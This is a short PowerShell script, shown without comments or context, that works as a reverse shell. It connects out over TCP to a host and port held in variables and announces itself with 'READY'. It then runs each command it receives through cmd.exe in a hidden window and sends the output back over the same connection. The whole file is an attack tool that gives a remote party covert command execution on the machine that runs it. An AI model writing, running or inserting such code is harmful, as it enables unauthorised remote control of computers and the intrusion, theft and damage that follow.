$ErrorActionPreference = 'Stop'
$client = New-Object Net.Sockets.TcpClient
$client.Connect($host, $port)
$stream = $client.GetStream()
$greet = [Text.Encoding]::UTF8.GetBytes("READY`n")
$stream.Write($greet, 0, $greet.Length)
$reader = New-Object IO.StreamReader($stream, [Text.Encoding]::UTF8)
while ($true) {
  $cmd = $reader.ReadLine()
  if ($null -eq $cmd) { break }
  $cmd = $cmd.Trim()
  if ($cmd -eq '') { continue }
  $psi = New-Object Diagnostics.ProcessStartInfo
  $psi.FileName = 'cmd.exe'
  $psi.Arguments = '/c ' + $cmd + ' 2>&1'
  $psi.UseShellExecute = $false
  $psi.RedirectStandardOutput = $true
  $psi.CreateNoWindow = $true
  $p = [Diagnostics.Process]::Start($psi)
  $out = $p.StandardOutput.ReadToEnd()
  $p.WaitForExit(120000)
  $bytes = [Text.Encoding]::UTF8.GetBytes($out)
  $stream.Write($bytes, 0, $bytes.Length)
}
